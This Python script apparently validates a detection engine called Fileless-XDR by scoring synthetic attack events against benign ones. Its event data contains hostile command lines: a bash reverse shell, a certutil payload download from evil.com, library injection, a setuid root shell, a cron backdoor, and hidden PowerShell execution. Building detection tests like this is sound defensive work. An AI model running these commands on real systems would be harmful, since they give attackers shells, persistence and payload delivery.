#!/usr/bin/env python3
"""
redteam_sims/simulate_attacks.py

Red Team Attack Simulator for Fileless-XDR validation.
Generates realistic attack events and injects them into the agent pipeline
to verify detection coverage across all attack categories.
"""

import sys
import os
import time
import json
import random

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from agent.event_normalizer import normalize_event
from agent.ml.feature_extractor import extract_features
from agent.rule_engine import score_event


ATTACK_SCENARIOS = [
    {
        "name": "Encoded PowerShell Download-Execute",
        "category": "T1059.001",
        "event": {
            "type": "proc", "pid": 7001, "ppid": 1, "uid": 0,
            "image": "C:\\Windows\\System32\\powershell.exe",
            "cmdline": "powershell -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==",
            "rwx_regions": 1, "unbacked_exec_pages": 0,
            "parent_image": "cmd.exe", "syscall": "execve",
        },
    },
    {
        "name": "Process Injection via ptrace",
        "category": "T1055.008",
        "event": {
            "type": "proc", "pid": 7002, "ppid": 500, "uid": 0,
            "image": "/usr/bin/gdb",
            "cmdline": "gdb -p 1234 -ex 'call dlopen(\"/tmp/evil.so\", 2)'",
            "rwx_regions": 3, "unbacked_exec_pages": 2,
            "parent_image": "/usr/bin/bash", "syscall": "ptrace",
            "target_pid": 1234, "dll_path": "/tmp/evil.so",
        },
    },
    {
        "name": "DLL Injection from temp directory",
        "category": "T1055.001",
        "event": {
            "type": "proc", "pid": 7003, "ppid": 100, "uid": 0,
            "image": "C:\\Users\\Public\\injector.exe",
            "cmdline": "inject --pid 5678 --dll C:\\Users\\Public\\evil.dll",
            "rwx_regions": 2, "unbacked_exec_pages": 1,
            "parent_image": "cmd.exe", "syscall": "mprotect",
            "target_pid": 5678, "dll_path": "C:\\Users\\Public\\evil.dll",
        },
    },
    {
        "name": "Privilege Escalation via setuid",
        "category": "T1548.001",
        "event": {
            "type": "proc", "pid": 7004, "ppid": 1000, "uid": 0,
            "image": "/usr/bin/python3",
            "cmdline": "python3 -c \"import os; os.setuid(0); os.system('/bin/bash')\"",
            "rwx_regions": 1, "unbacked_exec_pages": 0,
            "parent_image": "/usr/bin/bash", "syscall": "setuid",
        },
    },
    {
        "name": "LOLBins Chain - certutil download",
        "category": "T1218",
        "event": {
            "type": "proc", "pid": 7005, "ppid": 1, "uid": 0,
            "image": "C:\\Windows\\System32\\certutil.exe",
            "cmdline": "certutil -urlcache -split -f http://evil.com/payload.exe C:\\temp\\p.exe",
            "rwx_regions": 0, "unbacked_exec_pages": 0,
            "parent_image": "cmd.exe", "syscall": "execve",
        },
    },
    {
        "name": "Fileless Memory Execution (memfd_create)",
        "category": "T1620",
        "event": {
            "type": "proc", "pid": 7006, "ppid": 300, "uid": 0,
            "image": "/proc/self/fd/3",
            "cmdline": "memfd_create payload && exec",
            "rwx_regions": 4, "unbacked_exec_pages": 2,
            "parent_image": "/usr/bin/python3", "syscall": "memfd_create",
        },
    },
    {
        "name": "Persistence via crontab",
        "category": "T1053.003",
        "event": {
            "type": "proc", "pid": 7007, "ppid": 1, "uid": 0,
            "image": "/usr/bin/crontab",
            "cmdline": "crontab -e && echo '* * * * * /tmp/backdoor' >> /var/spool/cron/root",
            "rwx_regions": 0, "unbacked_exec_pages": 0,
            "parent_image": "/usr/bin/bash", "syscall": "execve",
        },
    },
    {
        "name": "Lateral Movement via psexec",
        "category": "T1021",
        "event": {
            "type": "proc", "pid": 7008, "ppid": 1, "uid": 0,
            "image": "/usr/bin/python3",
            "cmdline": "psexec.py domain/admin:password@10.0.0.2 cmd.exe",
            "rwx_regions": 0, "unbacked_exec_pages": 0,
            "parent_image": "/usr/bin/bash", "syscall": "execve",
        },
    },
    {
        "name": "Reverse Shell via bash",
        "category": "T1059.004",
        "event": {
            "type": "proc", "pid": 7009, "ppid": 1, "uid": 1000,
            "image": "/usr/bin/bash",
            "cmdline": "bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'",
            "rwx_regions": 0, "unbacked_exec_pages": 0,
            "parent_image": "/usr/bin/bash", "syscall": "execve",
        },
    },
    {
        "name": "WMI Remote Execution",
        "category": "T1047",
        "event": {
            "type": "proc", "pid": 7010, "ppid": 1, "uid": 0,
            "image": "C:\\Windows\\System32\\wmic.exe",
            "cmdline": "wmic process call create \"powershell -nop -w hidden -c IEX(payload)\"",
            "rwx_regions": 0, "unbacked_exec_pages": 0,
            "parent_image": "cmd.exe", "syscall": "execve",
        },
    },
]

BENIGN_SCENARIOS = [
    {"name": "Normal bash session", "event": {"type": "proc", "pid": 8001, "ppid": 1, "uid": 1000, "image": "/usr/bin/bash", "cmdline": "bash", "rwx_regions": 0, "unbacked_exec_pages": 0, "parent_image": "/usr/lib/systemd/systemd", "syscall": "execve"}},
    {"name": "Git pull", "event": {"type": "proc", "pid": 8002, "ppid": 1000, "uid": 1000, "image": "/usr/bin/git", "cmdline": "git pull origin main", "rwx_regions": 0, "unbacked_exec_pages": 0, "parent_image": "/usr/bin/bash", "syscall": "execve"}},
    {"name": "System service", "event": {"type": "proc", "pid": 8003, "ppid": 1, "uid": 33, "image": "/usr/sbin/nginx", "cmdline": "nginx -g daemon off", "rwx_regions": 0, "unbacked_exec_pages": 0, "parent_image": "/usr/lib/systemd/systemd", "syscall": "execve"}},
]


def run_simulation():
    """Run all attack scenarios through the detection pipeline."""
    print("=" * 70)
    print("  FILELESS-XDR RED TEAM SIMULATION")
    print("=" * 70)
    print()

    detected = 0
    missed = 0
    false_positives = 0
    results = []

    # Test malicious scenarios
    print("🔴 ATTACK SCENARIOS:")
    print("-" * 70)
    for scenario in ATTACK_SCENARIOS:
        evt = normalize_event(scenario["event"])
        score, severity, reasons, prob = score_event(evt)

        features = extract_features(evt)
        feature_sum = float(features.sum())

        is_detected = score > 0
        if is_detected:
            detected += 1
            status = "✅ DETECTED"
        else:
            missed += 1
            status = "❌ MISSED"

        results.append({
            "name": scenario["name"],
            "category": scenario["category"],
            "detected": is_detected,
            "score": score,
            "severity": severity,
            "reasons": reasons,
        })

        print(f"  {status} | {scenario['name']}")
        print(f"           MITRE: {scenario['category']} | Score: {score} | Severity: {severity}")
        print(f"           Reasons: {reasons}")
        print()

    # Test benign scenarios (should NOT trigger)
    print("\n🟢 BENIGN SCENARIOS (should NOT trigger):")
    print("-" * 70)
    for scenario in BENIGN_SCENARIOS:
        evt = normalize_event(scenario["event"])
        score, severity, reasons, prob = score_event(evt)

        if score > 0:
            false_positives += 1
            status = "⚠️ FALSE POSITIVE"
        else:
            status = "✅ CLEAN"

        print(f"  {status} | {scenario['name']} | Score: {score}")

    # Summary
    total_attacks = len(ATTACK_SCENARIOS)
    detection_rate = (detected / total_attacks * 100) if total_attacks > 0 else 0

    print()
    print("=" * 70)
    print("  SIMULATION RESULTS")
    print("=" * 70)
    print(f"  Attacks tested:    {total_attacks}")
    print(f"  Detected:          {detected}")
    print(f"  Missed:            {missed}")
    print(f"  Detection Rate:    {detection_rate:.1f}%")
    print(f"  False Positives:   {false_positives}/{len(BENIGN_SCENARIOS)}")
    print(f"  FP Rate:           {false_positives/len(BENIGN_SCENARIOS)*100:.1f}%")
    print("=" * 70)

    return detection_rate, false_positives


if __name__ == "__main__":
    run_simulation()
